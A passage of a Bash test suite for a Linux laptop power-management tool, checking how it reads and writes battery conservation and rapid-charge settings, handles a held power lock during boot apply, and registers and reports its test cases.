    rc=0
    out="$(run_cli apply --boot 2>&1 >/dev/null)" || rc=$?
    assert_eq '0' "$rc" 'rapid charge that cannot be read failed the boot apply'
    assert_contains 'WARNING: Rapid charge cannot be read through charge_types, so if the firmware had it on, the driver turns it off as conservation goes on.' \
        "$out" 'the boot apply did not warn that rapid charge cannot be read'
    assert_eq 'Long_Life' "$(<"$file")" 'the boot apply did not write Long_Life after the warning'

    printf 'Fast [Standard] Long_Life\n' > "$file"
    hold_power_lock_file
    exec {lock_fd}> "$STATE/power-v2.lock"
    flock -n "$lock_fd"
    before="$(charge_mode_digest)"
    rc=0
    out="$(exec {lock_fd}>&-; run_cli apply --boot 2>&1)" || rc=$?
    flock -u "$lock_fd"
    exec {lock_fd}>&-
    assert_eq '1' "$rc" 'the boot apply did not fail fast on a held lock'
    assert_contains 'Another power operation is already running' "$out" 'the boot apply did not explain the held lock'
    refute_contains 'Battery conservation' "$out" 'the boot apply touched the battery before it held the lock'
    assert_eq 'Fast [Standard] Long_Life' "$(<"$file")" 'the boot apply wrote charge_types while the lock was held'
    assert_eq "$before" "$(charge_mode_digest)" 'the boot apply changed something while the lock was held'
}

case_charge_mode_boot_apply_without_the_key_is_unchanged() {
    local backup="$SUITE_TMP/charge-mode-backup$CASE_NUMBER" with without before
    cp -a "$FAKE_ROOT_DIR" "$backup"
    rm -f "$POWER_SUPPLY/BAT0/charge_types"
    without="$(run_cli apply --boot 2>&1)"
    rm -rf "$FAKE_ROOT_DIR"
    cp -a "$backup" "$FAKE_ROOT_DIR"
    before="$(charge_mode_digest)"
    with="$(run_cli apply --boot 2>&1)"
    assert_eq "$without" "$with" 'apply --boot output changed with charge_types present and no key'
    refute_contains 'attery' "$with" 'apply --boot printed a battery line without the key'
    assert_eq "$(grep charge_types <<<"$before")" "$(grep charge_types <<<"$(charge_mode_digest)")" \
        'apply --boot without the key wrote charge_types'
    rm -rf "$backup"
}

run_case case_charge_mode_config_parse_errors_and_empty_means_unset \
    'BATTERY_CONSERVATION parses on or off, an empty value is unset, and a bad or duplicate value names its line'
run_case case_charge_mode_charge_types_layouts_report_in_every_view \
    'battery status, status, status --json and doctor report each charge_types layout, and read only'
run_case case_charge_mode_platform_layouts_report_in_every_view \
    'battery status, status, status --json and doctor report conservation_mode, both LenovoLegionLinux layouts and none'
run_case case_charge_mode_unreadable_charge_types_is_reported_never_written \
    'an unreadable charge_types is reported unreadable, the setter dies and the boot apply warns, and nothing is written'
run_case case_charge_mode_both_on_warns_in_doctor_and_notes_in_battery_status \
    'conservation and rapid charge both on is one doctor WARN and a note in battery status'
run_case case_charge_mode_doctor_warns_when_the_key_is_not_in_force \
    'doctor WARNs once when BATTERY_CONSERVATION is not in force, names rapid charge when it is the reason, and never fails'
run_case case_charge_mode_never_touches_conservation_mode_beside_charge_types \
    'with charge_types present, conservation_mode keeps its bytes and mtime through status, doctor, the setter and apply'
run_case case_charge_mode_setter_on_writes_long_life_and_appends_the_key \
    'battery conservation on writes Long_Life, appends the key last and keeps every other line byte for byte'
run_case case_charge_mode_setter_refuses_on_while_rapid_charge_is_on \
    'battery conservation on is refused while rapid charge is on, for charge_types and for conservation_mode'
run_case case_charge_mode_setter_off_while_fast_is_selected_writes_nothing \
    'battery conservation off with Fast selected writes nothing and records off; from Long_Life it writes Standard'
run_case case_charge_mode_setter_on_without_a_rapid_source_warns_then_writes \
    'battery conservation on warns when rapid charge cannot be read, then writes'
run_case case_charge_mode_setter_without_a_control_or_write_dies_and_keeps_config \
    'the setter dies with no control or a failed write and keeps config.conf, and the boot apply only warns'
run_case case_charge_mode_setter_fails_fast_on_a_held_lock \
    'the setter fails fast on a held power lock and changes nothing'
run_case case_charge_mode_argument_errors_come_before_any_read \
    'battery argument errors exit 1 before root, the lock or any read, and the setter has no dry run'
run_case case_charge_mode_unset_removes_the_key_or_changes_nothing \
    'unset removes only the key, and without it or without config.conf changes and creates nothing'
run_case case_charge_mode_select_delete_and_enable_keep_the_key \
    'select, enable --reapply-on and delete --force keep the key, an invalid one is dropped, and a damaged file keeps a valid one'
run_case case_charge_mode_boot_apply_holds_the_key \
    'apply --boot, apply --event and a plain apply hold the key, rapid charge on only warns, and a named apply never writes'
run_case case_charge_mode_boot_apply_without_the_key_is_unchanged \
    'without the key, apply --boot prints exactly what it printed before charge_types existed and writes no battery file'

registered="$CASE_NUMBER"
defined="$(declare -F | sed -n 's/^declare -f \(case_.*\)$/\1/p' | wc -l)"
assert_eq "$defined" "$registered" 'a case_* function was defined but never registered'

if (( ${#FAILED[@]} > 0 )); then
    printf '\n%d of %d branch cases failed:\n' "${#FAILED[@]}" "$CASE_NUMBER" >&2
    printf '  %s\n' "${FAILED[@]}" >&2
    exit 1
fi
printf 'All %d branch cases passed.\n' "$CASE_NUMBER"
